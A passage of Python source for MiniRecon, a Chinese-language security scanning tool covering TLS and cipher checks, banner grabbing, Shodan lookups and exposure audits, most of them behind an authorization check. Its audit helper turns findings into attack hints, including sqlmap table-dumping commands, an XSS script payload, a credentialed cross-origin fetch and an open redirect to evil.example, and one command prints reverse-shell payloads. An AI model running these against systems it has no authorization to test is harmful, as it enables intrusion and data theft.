            state, _output = _openssl_probe(host, port, [flag], timeout)
        if state == "local-unsupported":
            skipped.append(label)
            continue
        if state == "timeout" and label in ("TLS 1.0", "TLS 1.1"):
            skipped.append(f"{label}（无响应）")
            continue
        if state != "ok":
            if label in ("TLS 1.2", "TLS 1.3"):
                findings.append({"type": "tls-missing", "severity": "high",
                                 "title": f"不支持 {label}",
                                 "detail": "两次握手都被拒绝（非超时），建议升级配置"})
            continue
        if label in ("TLS 1.0", "TLS 1.1"):
            findings.append({"type": "tls-legacy", "severity": "medium",
                             "title": f"仍支持 {label}", "detail": "过时协议，建议从服务端关闭"})
        else:
            findings.append({"type": "tls-ok", "severity": "info",
                             "title": f"支持 {label}", "detail": "握手成功"})
    weak_state, weak_output = _openssl_probe(
        host, port, ["-tls1_2", "-cipher", "RC4-SHA:3DES:NULL:EXPORT"], timeout)
    if weak_state == "local-unsupported":
        skipped.append("弱套件")
    elif weak_state == "rejected":
        findings.append({"type": "tls-cipher-ok", "severity": "info",
                         "title": "服务端拒绝只带弱套件的握手", "detail": "TLS 1.2 下没有接受 RC4/3DES/NULL"})
    elif weak_state == "ok":
        suite = next((line.split(":", 1)[1].strip() for line in weak_output.splitlines()
                      if line.lower().startswith("ciphersuite")), "")
        if any(token in suite.upper() for token in ("RC4", "3DES", "NULL", "EXPORT")):
            findings.append({"type": "tls-weak-cipher", "severity": "high",
                             "title": "接受弱加密套件", "detail": suite})
        else:
            findings.append({"type": "tls-cipher-ok", "severity": "info",
                             "title": "未协商到弱套件", "detail": suite or "服务端选了较强套件"})
    if skipped:
        findings.append({"type": "tls-skip", "severity": "info",
                         "title": "部分项目本机 openssl 无法检测",
                         "detail": "、".join(skipped) + "（本机已禁用，不代表服务端不支持）"})
    if not findings:
        findings.append({"type": "tls-none", "severity": "info", "title": "没有完成 TLS 握手",
                         "detail": f"{host}:{port} 可能没开 TLS 或拒绝连接"})
    return findings


BANNER_PORTS = [21, 22, 25, 80, 110, 143, 443, 3306, 6379, 8000, 8080, 8443, 8765]


def _banner_text(data: bytes) -> str:
    return " ".join(data.decode("latin-1", "replace").replace("\x00", " ").split())[:160]


def _classify_banner(data: bytes) -> str:
    text = data.decode("latin-1", "replace")
    upper = text.upper()
    if upper.startswith("HTTP/"):
        return "HTTP 服务"
    if text.startswith("SSH-"):
        return "SSH"
    if upper.startswith("220") and any(word in upper for word in ("SMTP", "FTP", "ESMTP")):
        return "SMTP / FTP"
    if "+PONG" in text or text.startswith("-ERR") or "redis" in text.lower():
        return "Redis"
    if "mysql" in text.lower() or "mariadb" in text.lower():
        return "MySQL / MariaDB"
    if upper.startswith("RTSP"):
        return "RTSP"
    return "未知服务"


def banner_grab(host: str, ports: list | None = None, timeout: float = 3.0) -> list:
    host = _clean_host(host)
    ports = ports or BANNER_PORTS
    findings = []
    for port in ports:
        try:
            with socket.create_connection((host, port), timeout=timeout) as sock:
                sock.settimeout(timeout)
                if port in (80, 8000, 8080, 8765):
                    sock.sendall(f"HEAD / HTTP/1.0\r\nHost: {host}\r\n\r\n".encode())
                elif port == 6379:
                    sock.sendall(b"PING\r\n")
                try:
                    data = sock.recv(512)
                except socket.timeout:
                    data = b""
                if not data and port not in (80, 8000, 8080, 8765):
                    # 自定义端口也可能跑 HTTP：没等到 banner 就补一次 HEAD 探测
                    try:
                        sock.sendall(f"HEAD / HTTP/1.0\r\nHost: {host}\r\n\r\n".encode())
                        data = sock.recv(512)
                    except (OSError, socket.timeout):
                        data = b""
        except OSError:
            continue
        if not data:
            findings.append({"type": "banner-empty", "severity": "info",
                             "title": f"{port}/tcp 有服务但没主动回包",
                             "detail": "可能是 TLS，或需要先发协议数据", "port": port})
            continue
        findings.append({"type": "banner", "severity": "info",
                         "title": f"{port}/tcp {_classify_banner(data)}",
                         "detail": _banner_text(data), "port": port})
    if not findings:
        findings.append({"type": "banner-none", "severity": "info", "title": "没有抓到 banner",
                         "detail": f"试了 {len(ports)} 个常见端口"})
    return findings



def cmd_subdomain(args) -> None:
    target = parse_target(args.domain)
    ensure_scope(target, args.authorized, args.yes, "子域名枚举")
    words = load_wordlist(getattr(args, "wordlist", None))
    findings = subdomain_enum(target.host, timeout=args.timeout, threads=args.threads, words=words)
    if args.json:
        print(json.dumps({"target": target.host, "findings": findings}, ensure_ascii=False, indent=2))
    else:
        _out(f"发现 {len([f for f in findings if f['type'] == 'subdomain'])} 个子域名：")
        for finding in findings:
            _out(f"  [{finding['severity']:<6}] {finding['title']:<32} {finding['detail']}")
    hosts = [f["host"] for f in findings if f.get("type") == "subdomain"]
    if hosts:
        queue = BASE_DIR / "cache" / f"batch-{target.host}.txt"
        queue.parent.mkdir(parents=True, exist_ok=True)
        queue.write_text("\n".join(hosts) + "\n", encoding="utf-8")
        if not args.json:
            _out(f"批量队列已写入 {queue}（{len(hosts)} 个目标）")
            _out(f"  下一步：python3 minirecon.py scan -f {queue} --authorized --yes")
    save_report("subdomain", target.host, findings)


def cmd_leak(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "信息泄露扫描")
    findings = leak_scan(target.url, timeout=args.timeout)
    if args.json:
        print(json.dumps({"target": target.url, "findings": findings}, ensure_ascii=False, indent=2))
    else:
        _out(f"发现 {len(findings)} 条线索：")
        for finding in findings:
            _out(f"  [{finding['severity']:<6}] {finding['title']:<16} {finding['detail']}")
    save_report("leak", target.url, findings)


def cmd_redirect(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "开放重定向检测")
    findings = open_redirect_scan(target.url, timeout=args.timeout)
    if args.json:
        print(json.dumps({"target": target.url, "findings": findings}, ensure_ascii=False, indent=2))
    else:
        for finding in findings:
            _out(f"  [{finding['severity']:<6}] {finding['title']} — {finding['detail']}")
    save_report("redirect", target.url, findings)


def cmd_tlsconf(args) -> None:
    findings = tls_config(args.host, args.port, timeout=args.timeout)
    if args.json:
        print(json.dumps({"target": f"{_clean_host(args.host)}:{args.port}", "findings": findings},
                         ensure_ascii=False, indent=2))
    else:
        for finding in findings:
            _out(f"  [{finding['severity']:<6}] {finding['title']:<20} {finding['detail']}")
    save_report("tlsconf", f"{_clean_host(args.host)}:{args.port}", findings)


def cmd_banner(args) -> None:
    target = parse_target(args.target)
    ensure_scope(target, args.authorized, args.yes, "Banner 抓取")
    ports = parse_ports(args.ports) if args.ports else None
    findings = banner_grab(target.host, ports, timeout=args.timeout)
    if args.json:
        print(json.dumps({"target": target.host, "findings": findings}, ensure_ascii=False, indent=2))
    else:
        for finding in findings:
            _out(f"  {finding['title']:<28} {finding['detail']}")
    _assets_auto(target.host, "banner", [
        ("banner", str(finding["port"]), finding["detail"])
        for finding in findings if finding.get("type") == "banner" and finding.get("port")
    ])
    save_report("banner", target.host, findings)



EXPOSED_RISKY = {
    21: ("FTP", "medium"), 23: ("Telnet", "high"), 3389: ("RDP", "high"),
    5900: ("VNC", "high"), 3306: ("MySQL", "high"), 5432: ("PostgreSQL", "high"),
    6379: ("Redis", "high"), 27017: ("MongoDB", "high"), 9200: ("Elasticsearch", "high"),
}


# ---------------------------------------------------------------- Shodan 档案（被动查询）
#
# 数据源是 Shodan 官方的 InternetDB：免费、免注册、不需要 API key，
# 只返回全网普查里某个 IP 的端口 / 主机名 / CPE / CVE。
# 这是「查别人扫好的结果」，不会向目标发任何包，所以不走授权闸门。

INTERNETDB_URL = "https://internetdb.shodan.io"
INTERNETDB_CACHE = BASE_DIR / "cache" / "internetdb"
INTERNETDB_TTL = 7 * 86400  # Shodan 侧本来就是每周更新一次


def internetdb_lookup(ip: str, timeout: float = 8.0, use_cache: bool = True) -> dict:
    """查一个 IP 的 InternetDB 记录。

    返回 {ok, status, data, error, cached_at, from_cache}。
    HTTP 404 是正常结果：Shodan 没有这个 IP 的索引，不是错误。
    """
    path = INTERNETDB_CACHE / (ip.replace(":", "_") + ".json")
    if use_cache and path.exists():
        try:
            cached = json.loads(path.read_text(encoding="utf-8"))
            if time.time() - float(cached.get("cached_at") or 0) < INTERNETDB_TTL:
                return {"ok": True, "status": 200, "data": cached.get("data") or {},
                        "error": "", "cached_at": cached.get("cached_at"), "from_cache": True}
        except (OSError, ValueError, TypeError):
            pass

    response = http_request(f"{INTERNETDB_URL}/{urllib.parse.quote(ip, safe=':')}",
                            timeout=timeout)
    if not response.ok:
        return {"ok": False, "status": None, "data": None,
                "error": response.error or "网络不可达", "cached_at": None, "from_cache": False}
    if response.status == 404:
        return {"ok": True, "status": 404, "data": None, "error": "",
                "cached_at": None, "from_cache": False}
    if response.status != 200:
        return {"ok": False, "status": response.status, "data": None,
                "error": f"HTTP {response.status}：{response.body[:120]}",
                "cached_at": None, "from_cache": False}
    try:
        data = json.loads(response.body)
    except ValueError:
        return {"ok": False, "status": response.status, "data": None,
                "error": "响应不是 JSON", "cached_at": None, "from_cache": False}
    if use_cache:
        try:
            INTERNETDB_CACHE.mkdir(parents=True, exist_ok=True)
            path.write_text(json.dumps({"cached_at": time.time(), "data": data}, ensure_ascii=False),
                            encoding="utf-8")
        except OSError:
            pass
    return {"ok": True, "status": 200, "data": data, "error": "",
            "cached_at": time.time(), "from_cache": False}


def shodan_profile(host: str, timeout: float = 8.0, use_cache: bool = True) -> tuple[str, list]:
    """把一个 IP 的 Shodan 档案翻译成 findings；全程不发包到目标。"""
    host = _clean_host(host)
    ip = _resolve(host) or host
    try:
        address = ipaddress.ip_address(ip)
    except ValueError:
        raise SystemExit(f"无法解析 {host}：Shodan 按 IP 索引，域名要先能解析出 A/AAAA 记录。")

    result = internetdb_lookup(ip, timeout=timeout, use_cache=use_cache)
    if not result["ok"]:
        raise SystemExit(f"查询 Shodan 失败：{result['error']}"
                         "（访问 internetdb.shodan.io 失败，和目标无关）")

    if result["status"] == 404 or result["data"] is None:
        return ip, [{
            "type": "shodan-empty", "severity": "info", "confidence": "high",
            "title": "Shodan 没有这个 IP 的记录",
            "detail": "全网普查里没有它。这不等于没有暴露：可能在内网 / 保留地址、扫描时没回包，"
                      "或者服务只在某些时段开着。要确认「现在」，用 scan / banner / expose 自己扫。",
        }]

    data = result["data"]
    ports = sorted({int(port) for port in (data.get("ports") or []) if str(port).isdigit()})
    hostnames = [str(item) for item in (data.get("hostnames") or [])][:12]
    cpes = [str(item) for item in (data.get("cpes") or [])][:8]
    tags = [str(item) for item in (data.get("tags") or [])]
    vulns = [str(item) for item in (data.get("vulns") or [])]
    stamp = (datetime.fromtimestamp(float(result["cached_at"])).strftime("%Y-%m-%d %H:%M")
             if result.get("cached_at") else "时间未知")
    source = f"本地缓存，抓取于 {stamp}" if result.get("from_cache") else f"刚查到，{stamp}"

    findings = [{
        "type": "shodan-profile", "severity": "info", "confidence": "high",
        "title": "Shodan 历史档案",
        "detail": f"{len(ports)} 个端口、{len(hostnames)} 个主机名、{len(cpes)} 个 CPE、"
                  f"{len(vulns)} 个关联 CVE（{source}；Shodan 每周更新，不是实时状态）。",
        "ports": ports, "hostnames": hostnames, "cpes": cpes, "tags": tags, "vulns": vulns,
    }]

    if ports:
        findings.append({"type": "shodan-ports", "severity": "info", "title": "历史开放端口",
                         "detail": "、".join(str(port) for port in ports)})

    for port in ports:
        if port in EXPOSED_RISKY:
            service, severity = EXPOSED_RISKY[port]
            findings.append({
                "type": "shodan-port", "severity": severity, "confidence": "medium",
                "title": f"{port}/tcp {service} 曾被索引到",
                "detail": f"Shodan 历史快照里 {port}/tcp 是开的（{service}）。"
                          f"先自己确认现在还开不开：python3 minirecon.py banner {ip} --ports {port}",
            })

    for cve in vulns[:12]:
        findings.append({
            "type": "shodan-vuln", "severity": "high", "confidence": "low",
            "title": f"关联漏洞 {cve}",
            "detail": "Shodan 按服务版本匹配出的 CVE，不代表现在还打得到；先确认版本再判断。",
        })

    if cpes:
        findings.append({"type": "shodan-cpe", "severity": "info", "title": "指纹（CPE）",
                         "detail": "、".join(cpes)})
    if tags:
        findings.append({"type": "shodan-tag", "severity": "info", "title": "标签",
                         "detail": "、".join(tags)})
    if hostnames:
        findings.append({"type": "shodan-hostname", "severity": "info",
                         "title": "共享主机名（PTR）", "detail": "、".join(hostnames)})
    if address.is_private:
        findings.append({
            "type": "shodan-private", "severity": "info", "confidence": "low",
            "title": "这是内网 / 保留地址",
            "detail": "Shodan 偶尔也会索引到内网地址，多来自蜜罐或误报；别把它当成「你内网的真实状态」。",
        })
    return ip, findings


def cmd_shodan(args) -> None:
    host = args.host.strip()
    if host.lower() in ("self", "me", "auto", "我的"):
        resolved = public_ip()
        if not resolved:
            bad("没有取到公网出口 IP：检查网络，或直接把公网 IP 填进来。")
            raise SystemExit(3)
        host = resolved
    ip, findings = shodan_profile(host, timeout=args.timeout, use_cache=not args.no_cache)
    if args.json:
        print(json.dumps({
            "target": ip, "source": "internetdb.shodan.io",
            "note": "被动查询，未向目标发包；Shodan 每周更新，非实时",
            "findings": findings,
        }, ensure_ascii=False, indent=2))
    else:
        _out(f"Shodan 档案  {ip}")
        for finding in findings:
            _out(f"  [{finding['severity']:<6}] {finding['title']}")
            _out(f"           {finding['detail']}")
        _out("")
        _out("提示：被动查询（没向目标发包）；Shodan 每周快照，查不到 ≠ 没有暴露。")
    save_report("shodan", ip, findings,
                meta={"source": "internetdb.shodan.io", "passive": True})


def _whois_summary(ip: str, timeout: float = 10.0) -> str:
    if not shutil.which("whois"):
        return ""
    try:
        proc = subprocess.run(["whois", ip], capture_output=True, timeout=timeout)
    except (subprocess.TimeoutExpired, OSError):
        return ""
    text = proc.stdout.decode("utf-8", "replace")
    keep = []
    for line in text.splitlines():
        low = line.lower().strip()
        if low.startswith(("netname:", "orgname:", "org-name:", "country:", "descr:", "inetnum:", "route:")):
            value = line.split(":", 1)[1].strip()
            entry = f"{line.split(':', 1)[0].strip()}: {value}"
            if value and entry not in keep:
                keep.append(entry)
        if len(keep) >= 4:
            break
    return "；".join(keep)


def public_ip(timeout: float = 6.0) -> str:
    """查本机出口公网 IP（只读外部回显服务，不探任何目标）。"""
    for url in ("https://api.ipify.org", "https://ifconfig.me/ip"):
        response = http_request(url, timeout=timeout)
        if response.ok:
            candidate = response.body.strip()
            try:
                socket.inet_aton(candidate) if ":" not in candidate else socket.inet_pton(socket.AF_INET6, candidate)
            except OSError:
                continue
            return candidate
    return ""


def expose_check(host: str, ports: list | None = None, timeout: float = 4.0) -> list:
    """从「别人能查到什么」的角度体检自己的公网入口。"""
    host = _clean_host(host)
    ip = _resolve(host) or host
    findings = []

    ptr = ""
    try:
        ptr = socket.gethostbyaddr(ip)[0]
    except OSError:
        ptr = ""
    if ptr:
        findings.append({"type": "expose-ptr", "severity": "info",
                         "title": "PTR 反查", "detail": ptr})
    else:
        findings.append({"type": "expose-ptr", "severity": "info", "title": "没有 PTR 记录",
                         "detail": "家宽很常见；自己的 VPS 可在服务商控制台设 rDNS"})

    whois_line = _whois_summary(ip)
    findings.append({"type": "expose-whois", "severity": "info", "title": "WHOIS 归属",
                     "detail": whois_line or "没有取到 WHOIS（未装 whois 或查询超时）"})

    open_ports = scan_ports(host, ports or sorted(COMMON_PORTS), timeout)
    open_numbers = [port for port, _banner in open_ports]
    for port, _banner in open_ports:
        findings.append({"type": "open-port", "severity": "info",
                         "title": f"开放端口 {port}/tcp",
                         "detail": COMMON_PORTS.get(port, "unknown"), "port": port})
    for port in open_numbers:
        if port in EXPOSED_RISKY:
            name, severity = EXPOSED_RISKY[port]
            findings.append({"type": "expose-risky", "severity": severity,
                             "title": f"{name} 端口对公网开放（{port}）",
                             "detail": "管理/数据库服务不应直接暴露；用防火墙或隧道收口"})

    for port in open_numbers:
        for item in banner_grab(host, [port], timeout=timeout):
            if item["type"] == "banner":
                findings.append({"type": "expose-banner", "severity": "info",
                                 "title": f"{port}/tcp 对外可见的招牌",
                                 "detail": f"{item['title'].split(' ', 1)[-1]} — {item['detail'][:120]}",
                                 "port": port})
            elif item["type"] == "banner-empty":
                findings.append({"type": "expose-banner", "severity": "info",
                                 "title": f"{port}/tcp 不回 banner",
                                 "detail": "可能只接受特定协议，或前面有过滤"})

    for port in open_numbers:
        scheme = "https" if port in (443, 8443) else "http"
        try:
            info, http_findings = fingerprint(f"{scheme}://{host}:{port}", timeout=timeout + 2)
        except SystemExit:
            continue
        headers = info.get("headers") or {}
        server = headers.get("Server")
        if server:
            findings.append({"type": "expose-server", "severity": "info",
                             "title": f"{port}/tcp HTTP Server 头",
                             "detail": str(server)[:120], "port": port})
        title = info.get("title")
        if title:
            findings.append({"type": "expose-title", "severity": "info",
                             "title": f"{port}/tcp 页面标题", "detail": str(title)[:120],
                             "port": port})
        if scheme == "https":
            findings.extend(ssl_cert_info(host, port, timeout=timeout + 2))
        del http_findings

    if not open_numbers:
        findings.append({"type": "expose-none", "severity": "info", "title": "没有发现开放入口",
                         "detail": "常见端口都关着；这是好事"})
    return findings


def cmd_expose(args) -> None:
    host = args.host.strip().lower()
    if host in ("self", "me", "auto", "我的"):
        resolved = public_ip()
        if not resolved:
            raise SystemExit("没有取到公网出口 IP：检查网络，或直接把公网 IP 填进来")
        _out(f"本机出口公网 IP：{resolved}（可能受运营商 CGNAT 影响）")
        args.host = resolved
    target = parse_target(args.host)
    ensure_scope(target, args.authorized, args.yes, "暴露面自检")
    ports = parse_ports(args.ports) if args.ports else None
    findings = expose_check(target.host, ports, timeout=args.timeout)
    if args.json:
        print(json.dumps({"target": target.host, "findings": findings}, ensure_ascii=False, indent=2))
    else:
        _out(f"别人现在能看到 {target.host} 的这些信息：")
        for finding in findings:
            _out(f"  [{finding['severity']:<6}] {finding['title']:<28} {finding['detail']}")
    _assets_auto(target.host, "expose", [
        ("port", str(finding["port"]), finding.get("detail") or "")
        for finding in findings if finding.get("type") == "open-port" and finding.get("port")
    ])
    save_report("expose", target.host, findings)



def cmd_dns(args) -> None:
    findings = dns_lookup(args.host)
    if args.json:
        print(json.dumps({"target": args.host, "findings": findings}, ensure_ascii=False, indent=2))
    for finding in findings:
        _out(f"  {finding['title']:<8} {finding['detail']}")


def cmd_fingerprint(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "HTTP 指纹")
    info_data, findings = fingerprint(target.url, timeout=args.timeout)
    if args.json:
        print(json.dumps({"target": target.url, "info": info_data, "findings": findings},
                         ensure_ascii=False, indent=2))
        return
    if "error" in info_data:
        bad(f"请求失败：{info_data['error']}")
        return
    _out(f"  Status   {info_data['status']}  ({info_data['elapsed_ms']} ms, {info_data['bytes']} bytes)")
    _out(f"  Title    {info_data.get('title') or '-'}")
    for key, value in info_data["headers"].items():
        _out(f"  {key:<20} {value[:120]}")
    if info_data.get("hints"):
        _out(f"  Hints    {', '.join(info_data['hints'])}")
    for finding in findings:
        _out(f"  [!] {finding['detail']}")


def cmd_dirb(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "目录探测")
    words = load_wordlist(getattr(args, "wordlist", None))
    findings = dir_bruteforce(target.url, timeout=args.timeout, threads=args.threads, words=words)
    if args.json:
        print(json.dumps({"target": target.url, "findings": findings}, ensure_ascii=False, indent=2))
    else:
        _out(f"发现 {len(findings)} 条路径（词表 {len(words or DIR_WORDLIST)} 条 · 并发 {args.threads}）：")
        for finding in findings:
            _out(f"  [{finding['severity']:<6}] {finding['title']:<24} {finding['detail']}")
    save_report("dirb", target.url, findings)


def cmd_ssl(args) -> None:
    findings = ssl_cert_info(args.host, args.port)
    if args.json:
        print(json.dumps({"target": f"{args.host}:{args.port}", "findings": findings},
                         ensure_ascii=False, indent=2))
    for finding in findings:
        _out(f"  {finding['title']:<10} {finding['detail']}")


def cmd_xss(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "XSS 检测")
    findings = xss_scan(target.url, timeout=args.timeout)
    if args.json:
        print(json.dumps({"target": target.url, "findings": findings}, ensure_ascii=False, indent=2))
    elif findings:
        for finding in findings:
            _out(f"  [{finding['severity']:<6}] {finding['title']} — {finding['detail']}")
    else:
        warn("没有发现反射点")
    save_report("xss", target.url, findings)


def cmd_cors(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "CORS 检测")
    findings = cors_check(target.url, timeout=args.timeout)
    if args.json:
        print(json.dumps({"target": target.url, "findings": findings}, ensure_ascii=False, indent=2))
    for finding in findings:
        _out(f"  [{finding['severity']:<6}] {finding['title']} — {finding['detail']}")


def cmd_codec(args) -> None:
    findings = codec_transform(args.text, args.op)
    if args.json:
        print(json.dumps({"findings": findings}, ensure_ascii=False, indent=2))
    for finding in findings:
        _out(finding["detail"])


def cmd_jwt(args) -> None:
    findings = jwt_decode(args.token)
    if args.json:
        print(json.dumps({"findings": findings}, ensure_ascii=False, indent=2))
    for finding in findings:
        _out(f"# {finding['title']}")
        _out(finding["detail"])


def cmd_payload(args) -> None:
    findings = reverse_shells(args.lhost, args.lport)
    if args.json:
        print(json.dumps({"findings": findings}, ensure_ascii=False, indent=2))
        return
    warn("以下 payload 仅用于你拥有或已获授权的目标；MiniRecon 只生成文本，不执行。")
    for finding in findings:
        _out(f"\n# {finding['title']}  ({finding['note']})")
        _out(finding["detail"])


def cmd_net(args) -> None:
    findings, output = net_diag(args.action, args.host)
    if args.json:
        print(json.dumps({"target": args.host, "findings": findings, "output": output},
                         ensure_ascii=False, indent=2))
        return
    for finding in findings:
        _out(f"  {finding['title']}：{finding['detail']}")
    if output:
        _out("\n" + output)


def cmd_web(args) -> None:
    import web  # 同目录模块

    if args.host not in ("127.0.0.1", "localhost", "::1"):
        _out(
            f"⚠ 控制台监听在 {args.host}，且没有登录鉴权。只在可信网络使用，"
            "或在外层用 `-p 127.0.0.1:8764:8764` 只映射本机端口。"
        )
    web.serve(host=args.host, port=args.port, open_browser=not args.no_open)


# ---------------------------------------------------------------- 一键体检

AUDIT_COVERAGE = [
    "登录态 / 后台功能（需要账号和会话）",
    "业务逻辑（越权、支付、下单、文件上传）",
    "API 参数（JSON / GraphQL，除非页面表单里出现）",
    "前端 JS 漏洞与第三方依赖 CVE",
    "服务端版本 CVE 匹配（只报 banner，不对比漏洞库）",
]

SEVERITY_ORDER = {"high": 0, "medium": 1, "low": 2, "info": 3}

SEVERITY_LABEL = {"high": "高", "medium": "中", "low": "低", "info": "信息"}


_AUDIT_TIMELINE: list | None = None
_AUDIT_START = 0.0


def _audit_safe(findings: list, label: str, fn, *args, **kwargs) -> list:
    """单步失败不中断体检；把错误降级成一条 warning。"""
    started = time.time()
    try:
        result = fn(*args, **kwargs) or []
    except SystemExit as exc:
        warn(f"{label} 跳过：{exc}")
        _timeline_add(label, 0, started, skipped=str(exc))
        return []
    except Exception as exc:  # noqa: BLE001 - 体检不允许因单步异常整体失败
        warn(f"{label} 失败：{exc}")
        _timeline_add(label, 0, started, skipped=f"{type(exc).__name__}: {exc}")
        return []
    findings.extend(result)
    _timeline_add(label, len(result), started)
    return result


def _timeline_add(label: str, count: int, started: float, skipped: str = "") -> None:
    if _AUDIT_TIMELINE is None:
        return
    _AUDIT_TIMELINE.append({
        "at": round(started - _AUDIT_START, 1),
        "label": label,
        "count": count,
        "seconds": round(time.time() - started, 2),
        "skipped": skipped,
    })


def _audit_attack(finding: dict, target: "Target") -> dict | None:
    """把一条 finding 翻译成「可能攻击 → 当前能否复现 → 怎么做」。"""
    kind = finding.get("type", "")
    raw_url = finding.get("target") or target.url
    url = raw_url if "://" in raw_url else target.url
    param = finding.get("param") or "参数"
    host = target.host
    hostport = f"{host}:{target.port}" if target.port and target.port not in (80, 443) else host
    location = (finding.get("location") or "GET").upper()

    if kind in ("sqli-error", "sqli-boolean"):
        payload_value = str(finding.get("payload") or "1'")
        if location == "POST":
            how = (
                f'python3 minirecon.py sqlmap "{url}" '
                f'--data "{param}=<上面的 payload>" --args "--level=3 --tables"'
            )
        else:
            probe_url = with_param(url, param, payload_value) if finding.get("param") else url
            how = f'python3 minirecon.py sqlmap "{probe_url}" --args "--level=3 --tables"'
        return {
            "kind": kind,
            "technique": "SQL 注入：绕过登录 / 拖库 / 读敏感表",
            "can": "可以复现（MiniRecon 已确认注入迹象，sqlmap 可继续取数）",
            "how": how,
        }
    if kind == "xss-reflect":
        how = (
            f'python3 minirecon.py xss "{url}"\n'
            f'  手工验证：把参数 {param} 换成 <script>alert(1)</script> 后打开构造的 URL；'
            f"要让别人中招，还需受害者点击（钓鱼 / 社工）"
        )
        return {"kind": kind, "technique": "反射型 XSS：钓鱼链接 / 会话窃取",
                "can": "可以复现（反射已确认；脚本执行需受害者点击）", "how": how}
    if kind == "xss-encoded":
        return {"kind": kind, "technique": "参数反射（HTML 已编码）", "can": "不能直接利用（编码后不执行）",
                "how": "换其他参数 / 上下文再试；例如 JS 字符串、属性、URL 内反射"}
    if kind.startswith("cors-"):
        how = (
            f'攻击者在任意站点写一段 JS：fetch("{url}", {{credentials:"include"}}) '
            "然后读响应；MiniRecon 只确认配置层面是否反射 Origin / 允许凭证",
        )
        can = "可以复现（配置层面）；跨域读取成功还需受害者已登录"
        if kind == "cors-none":
            return None
        return {"kind": kind, "technique": "CORS 配置缺陷：跨站读取接口数据", "can": can,
                "how": "".join(how)}
    if kind == "open-redirect":
        return {"kind": kind, "technique": "开放重定向：钓鱼跳转 / OAuth 回调劫持",
                "can": "可以复现（Location 已命中外部域名）",
                "how": f'把参数 {param} 换成 https://evil.example ，构造出的 URL 直接发给受害者'}
    if kind.startswith("leak-") and kind != "leak-none":
        return {"kind": kind, "technique": "泄露凭据 / 密钥 → 直接调用对应服务",
                "can": "部分（已拿到明文线索，能否利用取决于该凭据的真实权限）",
                "how": "先验证是否仍有效（只对自有资产）；然后立即在对应平台轮换 / 吊销"}
    if kind == "dir-found":
        return {"kind": kind, "technique": "隐藏入口（后台 / 备份 / 配置）可直接访问",
                "can": "可以复现（路径可访问）",
                "how": f'curl -i "{finding.get("url") or url}" ，或浏览器打开确认内容'}
    if kind == "missing-security-header":
        return {"kind": kind, "technique": "加固缺失：点击劫持 / XSS 缓解 / MIME 嗅探",
                "can": "不能直接攻击（属加固项，不构成独立漏洞）",
                "how": "在响应头补 CSP、X-Frame-Options、X-Content-Type-Options；用 curl -I 复核"}
    if kind in ("tls-legacy", "tls-weak-cipher"):
        return {"kind": kind, "technique": "TLS 降级 / 中间人（需要网络位置）",
                "can": "部分（配置已确认；真正利用需要 MITM 位置）",
                "how": f"testssl.sh --color 0 {host}  复核；服务端关闭 TLS 1.0/1.1 与弱套件"}
    if kind == "tls-missing":
        return {"kind": kind, "technique": "TLS 协议版本不足", "can": "不能直接攻击（兼容性 / 合规问题）",
                "how": "升级到 TLS 1.2 / 1.3，并复查证书链"}
    if kind in ("ssl-expired", "ssl-expiring"):
        return {"kind": kind, "technique": "证书失效：浏览器拦截 / 中间人风险",
                "can": "不能直接攻击（运营风险）",
                "how": "续期证书；到期后用 openssl s_client 复核"}
    if kind in ("open-port", "expose-risky"):
        port = finding.get("port") or target.port
        return {"kind": kind, "technique": f"对外暴露的服务：{finding.get('title', '')}",
                "can": "部分（暴露面已确认；能否攻击取决于该服务版本与配置，MiniRecon 不做 CVE 匹配）",
                "how": f"python3 minirecon.py banner {host} --ports {port} ；再用版本号查对应漏洞库"}
    return None


def audit_target(url: str, timeout: float = 8.0, ports: list | None = None,
                 deep: bool = True, do_whois: bool = True) -> dict:
    global _AUDIT_TIMELINE, _AUDIT_START
    _AUDIT_START = time.time()
    _AUDIT_TIMELINE = []
    target = parse_target(url)
    findings: list[dict] = []
    info: dict = {"url": target.url, "scheme": target.scheme, "host": target.host,
                  "port": target.port, "whois": "", "cert": {}, "hints": [], "headers": {}}

    fp_info, fp_findings = fingerprint(target.url, timeout=timeout)
    if "error" in fp_info:
        raise SystemExit(f"目标无法访问：{target.url}（{fp_info['error']}）")
    info.update({
        "status": fp_info.get("status"),
        "elapsed_ms": fp_info.get("elapsed_ms"),
        "bytes": fp_info.get("bytes"),
        "title": fp_info.get("title") or "",
        "hints": fp_info.get("hints") or [],
        "headers": fp_info.get("headers") or {},
        "missing_headers": fp_info.get("missing_headers") or [],
    })
    findings.extend(fp_findings)

    ip = _resolve(target.host) or target.host
    info["ip"] = ip
    dns_findings = _audit_safe(findings, "DNS 解析", dns_lookup, target.host)
    info["dns"] = [item["detail"] for item in dns_findings if item["type"] in ("dns-a", "dns-aaaa")]
    info["ptr"] = next(
        (item["detail"].split(" → ")[-1] for item in dns_findings if item["type"] == "dns-ptr"), ""
    )

    scan_list = list(ports) if ports else sorted(COMMON_PORTS)
    if target.port and target.port not in scan_list:
        scan_list.append(target.port)
        scan_list.sort()
    try:
        open_ports = scan_ports(target.host, scan_list, min(1.5, max(0.4, timeout)))
    except Exception as exc:  # noqa: BLE001 - 端口扫描失败不阻断体检
        warn(f"端口扫描 失败：{exc}")
        open_ports = []
    open_numbers = [port for port, _banner in open_ports]
    info["open_ports"] = [
        {"port": port, "service": COMMON_PORTS.get(port, "unknown")}
        for port in open_numbers
    ]
    for port in open_numbers:
        findings.append({"type": "open-port", "severity": "info",
                         "title": f"开放端口 {port}/tcp",
                         "detail": COMMON_PORTS.get(port, "unknown"), "port": port})
    if open_numbers:
        findings.extend(_audit_safe(findings, "Banner 抓取", banner_grab, target.host,
                                    open_numbers[:12], min(3.0, max(1.0, timeout))))

    if target.scheme == "https" and (target.port in open_numbers or target.port == 443):
        cert_findings = _audit_safe(findings, "证书读取", ssl_cert_info, target.host,
                                    target.port, timeout)
        info["cert"] = {item["title"]: item["detail"] for item in cert_findings if item["type"] == "ssl-cert"}
        _audit_safe(findings, "TLS 配置", tls_config, target.host, target.port, timeout)
    if do_whois:
        whois_line = _whois_summary(ip, timeout=6.0)
        if whois_line:
            info["whois"] = whois_line
            findings.append({"type": "audit-whois", "severity": "info",
